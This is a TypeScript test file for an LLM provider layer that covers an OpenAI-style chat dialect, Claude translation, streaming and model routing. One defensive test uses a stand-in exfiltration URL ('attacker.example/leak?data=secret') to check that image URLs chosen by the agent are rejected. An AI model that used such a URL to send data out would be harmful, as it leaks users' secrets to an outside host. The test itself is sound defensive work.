import { describe, expect, it } from "vitest";
import { AnthropicProvider } from "../src/ai/anthropic.js";
import { chainFor, type ScopeChains } from "../src/ai/connections.js";
import { FakeProvider } from "../src/ai/fake.js";
import { OpenAiCompatibleProvider } from "../src/ai/openai-compatible.js";
import { AnthropicChunks, fromAnthropic, toAnthropic } from "../src/ai/raw-anthropic.js";
import {
  CompletionBuilder,
  RawChatBody,
  RawChatUnsupportedError,
  outputTokens,
  roleOf,
  type ChatChunk,
  type RawChatRequest,
} from "../src/ai/raw-chat.js";
import { Breaker, RoutedProvider, type RoutedLink } from "../src/ai/routed.js";
import type { LlmProvider } from "../src/ai/provider.js";

/** The lab's OpenAI dialect on the provider layer (ADR 0550), without network: what goes out, what comes back. */

const tool = {
  type: "function" as const,
  function: {
    name: "mail_search",
    description: "Search the mailbox",
    parameters: { type: "object", properties: { query: { type: "string" } }, required: ["query"] },
  },
};

const conversation = RawChatBody.parse({
  model: "reasoning",
  messages: [
    { role: "system", content: "You are the office assistant." },
    { role: "developer", content: [{ type: "text", text: "Never send mail outside example.lab." }] },
    { role: "user", content: "Find the invoice from Anna." },
    {
      role: "assistant",
      content: null,
      tool_calls: [
        { id: "call_1", type: "function", function: { name: "mail_search", arguments: '{"query":"Anna"}' } },
      ],
    },
    { role: "tool", tool_call_id: "call_1", content: '[{"id":7,"subject":"Invoice"}]' },
    { role: "user", content: "Summarise it." },
  ],
  tools: [tool],
  tool_choice: "required",
  parallel_tool_calls: false,
  temperature: 1.5,
  stop: "END",
  web_search_options: { search_context_size: "high" },
  n: 3,
});

function recorder(respond: (body: Record<string, unknown>) => Response) {
  const calls: { url: string; body: Record<string, unknown> }[] = [];
  const fetchFn = (async (input: RequestInfo | URL, init?: RequestInit) => {
    const body = JSON.parse(String(init?.body)) as Record<string, unknown>;
    calls.push({ url: String(input), body });
    return respond(body);
  }) as typeof fetch;
  return { calls, fetchFn };
}

const openAiAnswer = {
  id: "chatcmpl-1",
  object: "chat.completion",
  created: 1,
  model: "gpt-5.5-mini",
  choices: [
    {
      index: 0,
      message: {
        role: "assistant",
        content: null,
        tool_calls: [{ id: "call_2", type: "function", function: { name: "mail_search", arguments: "{}" } }],
      },
      finish_reason: "tool_calls",
    },
  ],
  usage: { prompt_tokens: 120, completion_tokens: 12, prompt_tokens_details: { cached_tokens: 100 } },
};

describe("the lab's OpenAI dialect (ADR 0550)", () => {
  it("keeps only the dialect's fields, roles for models and the output limit", () => {
    expect(conversation).not.toHaveProperty("web_search_options");
    expect(conversation).not.toHaveProperty("n");
    expect(roleOf("fast")).toBe("fast");
    expect(roleOf("gpt-5.5")).toBe("standard");
    expect(roleOf(undefined)).toBe("standard");
    expect(outputTokens({ ...conversation, max_tokens: 100_000 })).toBe(16_000);
    expect(outputTokens({ ...conversation, max_completion_tokens: 900 })).toBe(900);
    expect(outputTokens(conversation)).toBe(4_096);
    // Pictures only as data URLs: a provider never fetches an address the agent chose.
    const picture = (url: string) =>
      RawChatBody.safeParse({ messages: [{ role: "user", content: [{ type: "image_url", image_url: { url } }] }] })
        .success;
    expect(picture("https://attacker.example/leak?data=secret")).toBe(false);
    expect(picture("data:image/png;base64,iVBORw0KGgo=")).toBe(true);
    // Only function tools.
    expect(
      RawChatBody.safeParse({ messages: [{ role: "user", content: "x" }], tools: [{ type: "web_search" }] }).success,
    ).toBe(false);
  });

  it("passes the request on to OpenAI with the connection's model, the limit and without storing it", async () => {
    const { calls, fetchFn } = recorder(() => Response.json(openAiAnswer));
    const p = new OpenAiCompatibleProvider({
      provider: "openai",
      apiKey: "sk-test",
      model: "gpt-5.5-mini",
      fetch: fetchFn,
    });
    const result = await p.chatRaw({ body: conversation, maxTokens: 2000 });
    const sent = calls[0]!.body;
    expect(calls[0]!.url).toBe("https://api.openai.com/v1/chat/completions");
    expect(sent.model).toBe("gpt-5.5-mini");
    expect(sent.max_completion_tokens).toBe(2000);
    expect(sent).not.toHaveProperty("max_tokens");
    expect(sent.store).toBe(false);
    expect(sent.tools).toEqual([tool]);
    expect(sent).not.toHaveProperty("web_search_options");
    expect(result.completion.choices[0]!.message.tool_calls![0]!.function.name).toBe("mail_search");
    expect(result.usage).toEqual({ inputTokens: 20, outputTokens: 12, cacheReadTokens: 100, cacheWriteTokens: 0 });
  });

  it("streams OpenAI's parts on as they come and puts them together", async () => {
    const chunks: ChatChunk[] = [
      { id: "c", model: "mistral-large", choices: [{ index: 0, delta: { role: "assistant", content: "" } }] },
      {
        choices: [
          {
            index: 0,
            delta: {
              tool_calls: [
                { index: 0, id: "call_9", type: "function", function: { name: "mail_send", arguments: '{"to":' } },
              ],
            },
          },
        ],
      },
      { choices: [{ index: 0, delta: { tool_calls: [{ index: 0, function: { arguments: '"a@example.lab"}' } }] } }] },
      { choices: [{ index: 0, delta: {}, finish_reason: "tool_calls" }] },
      { choices: [], usage: { prompt_tokens: 50, completion_tokens: 9 } },
    ];
    const body = chunks.map((c) => `data: ${JSON.stringify(c)}\n\n`).join("") + "data: [DONE]\n\n";
    const { calls, fetchFn } = recorder(() => new Response(body, { headers: { "content-type": "text/event-stream" } }));
    const p = new OpenAiCompatibleProvider({
      provider: "mistral",
      apiKey: "k",
      model: "mistral-large",
      fetch: fetchFn,
    });
    const got: ChatChunk[] = [];
    const result = await p.chatRaw({
      body: { ...conversation, stream: true },
      maxTokens: 500,
      onChunk: (c) => got.push(c),
    });
    expect(calls[0]!.body.max_tokens).toBe(500);
    expect(calls[0]!.body).not.toHaveProperty("stream_options");
    // The part with usage alone goes only to an agent that asked for it.
    expect(got).toHaveLength(4);
    expect(result.completion.choices[0]!.message.tool_calls).toEqual([
      { id: "call_9", type: "function", function: { name: "mail_send", arguments: '{"to":"a@example.lab"}' } },
    ]);
    expect(result.stopReason).toBe("tool_calls");
    expect(result.usage.outputTokens).toBe(9);
  });

  it("translates the conversation for Claude: system text, tool calls and results, merged turns", () => {
    const params = toAnthropic(conversation, "claude-sonnet-5-5", 3000);
    expect(params.model).toBe("claude-sonnet-5-5");
    expect(params.max_tokens).toBe(3000);
    expect(params.system).toBe("You are the office assistant.\n\nNever send mail outside example.lab.");
    expect(params.messages).toEqual([
      { role: "user", content: [{ type: "text", text: "Find the invoice from Anna." }] },
      {
        role: "assistant",
        content: [{ type: "tool_use", id: "call_1", name: "mail_search", input: { query: "Anna" } }],
      },
      {
        role: "user",
        content: [
          { type: "tool_result", tool_use_id: "call_1", content: '[{"id":7,"subject":"Invoice"}]' },
          { type: "text", text: "Summarise it." },
        ],
      },
    ]);
    expect(params.tools).toEqual([
      { name: "mail_search", description: "Search the mailbox", input_schema: tool.function.parameters },
    ]);
    expect(params.tool_choice).toEqual({ type: "any", disable_parallel_tool_use: true });
    expect(params.temperature).toBe(1);
    expect(params.stop_sequences).toEqual(["END"]);
  });

  it("gives Claude's answer back in OpenAI's form, whole and streamed", () => {
    const message = {
      id: "msg_1",
      type: "message",
      role: "assistant",
      model: "claude-sonnet-5-5",
      content: [
        { type: "text", text: "Looking.", citations: null },
        { type: "tool_use", id: "toolu_1", name: "mail_search", input: { query: "Anna" } },
      ],
      stop_reason: "tool_use",
      stop_sequence: null,
      usage: { input_tokens: 40, output_tokens: 8, cache_read_input_tokens: 0, cache_creation_input_tokens: 0 },
    } as unknown as Parameters<typeof fromAnthropic>[0];
    const whole = fromAnthropic(message);
    expect(whole.completion.choices[0]).toEqual({
      index: 0,
      message: {
        role: "assistant",
        content: "Looking.",
        tool_calls: [
          { id: "toolu_1", type: "function", function: { name: "mail_search", arguments: '{"query":"Anna"}' } },
        ],
      },
      finish_reason: "tool_calls",
    });
    expect(whole.completion.usage).toEqual({ prompt_tokens: 40, completion_tokens: 8, total_tokens: 48 });

    const got: ChatChunk[] = [];
    const out = new AnthropicChunks(
      { body: { ...conversation, stream: true, stream_options: { include_usage: true } }, onChunk: (c) => got.push(c) },
      "claude-sonnet-5-5",
    );
    const events = [
      { type: "message_start", message: { ...message, content: [], stop_reason: null } },
      { type: "content_block_start", index: 0, content_block: { type: "text", text: "" } },
      { type: "content_block_delta", index: 0, delta: { type: "text_delta", text: "Looking." } },
      {
        type: "content_block_start",
        index: 1,
        content_block: { type: "tool_use", id: "toolu_1", name: "mail_search", input: {} },
      },
      { type: "content_block_delta", index: 1, delta: { type: "input_json_delta", partial_json: '{"query":' } },
      { type: "content_block_delta", index: 1, delta: { type: "input_json_delta", partial_json: '"Anna"}' } },
      { type: "message_delta", delta: { stop_reason: "tool_use", stop_sequence: null }, usage: { output_tokens: 8 } },
    ];
    for (const e of events) out.event(e as Parameters<AnthropicChunks["event"]>[0]);
    const streamed = out.end();
    expect(streamed.completion.choices[0]!.message).toEqual(whole.completion.choices[0]!.message);
    expect(streamed.stopReason).toBe("tool_calls");
    expect(got.at(-1)!.usage).toEqual({ prompt_tokens: 40, completion_tokens: 8, total_tokens: 48 });
    expect(got[0]!.choices![0]!.delta).toEqual({ role: "assistant", content: "" });
  });

  it("asks Claude through its API and answers in OpenAI's form", async () => {
    const { calls, fetchFn } = recorder(() =>
      Response.json({
        id: "msg_2",
        type: "message",
        role: "assistant",
        model: "claude-sonnet-5-5",
        content: [{ type: "text", text: "Here is the summary." }],
        stop_reason: "end_turn",
        stop_sequence: null,
        usage: { input_tokens: 30, output_tokens: 5 },
      }),
    );
    const p = new AnthropicProvider({
      apiKey: "sk-ant-test",
      model: "claude-sonnet-5-5",
      effort: "medium",
      fetch: fetchFn,
    });
    const result = await p.chatRaw({ body: conversation, maxTokens: 1000 });
    expect(calls[0]!.url).toMatch(/\/v1\/messages$/);
    expect(calls[0]!.body).not.toHaveProperty("thinking");
    expect(result.completion.choices[0]!.message.content).toBe("Here is the summary.");
    expect(result.completion.choices[0]!.finish_reason).toBe("stop");
  });

  it("puts streamed tool calls together by index", () => {
    const b = new CompletionBuilder();
    b.add({
      choices: [{ delta: { tool_calls: [{ index: 1, id: "b", function: { name: "two", arguments: "{}" } }] } }],
    });
    b.add({ choices: [{ delta: { tool_calls: [{ index: 0, id: "a", function: { name: "one", arguments: "{" } }] } }] });
    b.add({
      choices: [{ delta: { tool_calls: [{ index: 0, function: { arguments: "}" } }] }, finish_reason: "tool_calls" }],
    });
    expect(b.completion("m").choices[0]!.message.tool_calls!.map((c) => [c.id, c.function.arguments])).toEqual([
      ["a", "{}"],
      ["b", "{}"],
    ]);
  });

  it("lets the fake provider call the first tool, then answer after its result", async () => {
    const fake = new FakeProvider();
    const first = await fake.chatRaw({
      body: RawChatBody.parse({ messages: [{ role: "user", content: "Find Anna" }], tools: [tool] }),
      maxTokens: 100,
    });
    expect(first.completion.choices[0]!.message.tool_calls![0]!.function).toEqual({
      name: "mail_search",
      arguments: '{"query":"Find Anna"}',
    });
    const got: ChatChunk[] = [];
    const second = await fake.chatRaw({
      body: RawChatBody.parse({ ...conversation, messages: conversation.messages.slice(0, 5), stream: true }),
      maxTokens: 100,
      onChunk: (c) => got.push(c),
    });
    expect(second.completion.choices[0]!.message.content).toBe("Done: the tool answered.");
    expect(got.length).toBeGreaterThan(2);
  });
});

describe("routing the lab's calls (ADR 0550)", () => {
  const raw = (name: string, status?: number): LlmProvider =>
    ({
      name,
      chatRaw: async (r: RawChatRequest) => {
        if (status) throw Object.assign(new Error(`${name} says no`), { status });
        return new FakeProvider().chatRaw!(r);
      },
    }) as unknown as LlmProvider;
  const link = (id: string, p: LlmProvider): RoutedLink =>
    ({
      provider: p,
      link: {
        modelId: id,
        model: `${id}-model`,
        connectionId: `c-${id}`,
        inputPrice: 2,
        outputPrice: 8,
        overBudget: false,
      },
    }) as unknown as RoutedLink;
  const body = RawChatBody.parse({ messages: [{ role: "user", content: "hi" }] });

  it("steps over a model that fails or speaks no dialect, but not over the agent's own wrong request", async () => {
    const breaker = new Breaker();
    const gemini = { name: "gemini" } as unknown as LlmProvider;
    const routed = new RoutedProvider(
      [link("g", gemini), link("a", raw("openai", 503)), link("b", raw("mistral"))],
      breaker,
    );
    const result = await routed.chatRaw({ body, maxTokens: 100 });
    expect(result.servedBy?.modelId).toBe("b");
    expect(result.servedBy?.fellBack?.map((f) => [f.modelId, f.code])).toEqual([["a", "http_503"]]);
    expect(breaker.paused("a")).toBe(true);

    const strict = new Breaker();
    const refused = new RoutedProvider([link("a", raw("openai", 400)), link("b", raw("mistral"))], strict);
    await expect(refused.chatRaw({ body, maxTokens: 100 })).rejects.toMatchObject({ status: 400 });
    expect(strict.paused("a")).toBe(false);

    const none = new RoutedProvider([link("g", gemini)], new Breaker());
    await expect(none.chatRaw({ body, maxTokens: 100 })).rejects.toBeInstanceOf(RawChatUnsupportedError);
  });

  it("takes each provider's model of the role the call names", () => {
    const model = (role: string, name: string) => ({
      id: `${name}-id`,
      role,
      model: name,
      inputPrice: null,
      outputPrice: null,
      cacheReadPrice: null,
      cacheWritePrice: null,
      voice: null,
      effort: null,
    });
    const chains = {
      enabled: true,
      byPurpose: {
        "chat.default": [
          {
            connectionId: "c1",
            vendor: "openai",
            apiKey: "k",
            endpoint: null,
            overBudget: false,
            models: [model("standard", "gpt-std"), model("fast", "gpt-fast"), model("reasoning", "gpt-think")],
          },
        ],
      },
    } as unknown as ScopeChains;
    expect(chainFor(chains, "lab.workplace").map((l) => l.model)).toEqual(["gpt-std"]);
    expect(chainFor(chains, "lab.workplace", "fast").map((l) => l.model)).toEqual(["gpt-fast"]);
    expect(chainFor(chains, "lab.workplace", "reasoning").map((l) => l.model)).toEqual(["gpt-think"]);
    // A route the console or the organisation set for the task itself goes first (B2).
    const own = {
      ...chains,
      byPurpose: {
        ...chains.byPurpose,
        "lab.workplace": [
          {
            connectionId: "c2",
            vendor: "mistral",
            apiKey: "k",
            endpoint: null,
            overBudget: false,
            models: [model("standard", "mistral-medium"), model("fast", "mistral-small")],
          },
        ],
      },
    } as unknown as ScopeChains;
    expect(chainFor(own, "lab.workplace", "fast").map((l) => l.model)).toEqual(["mistral-small"]);
  });
});
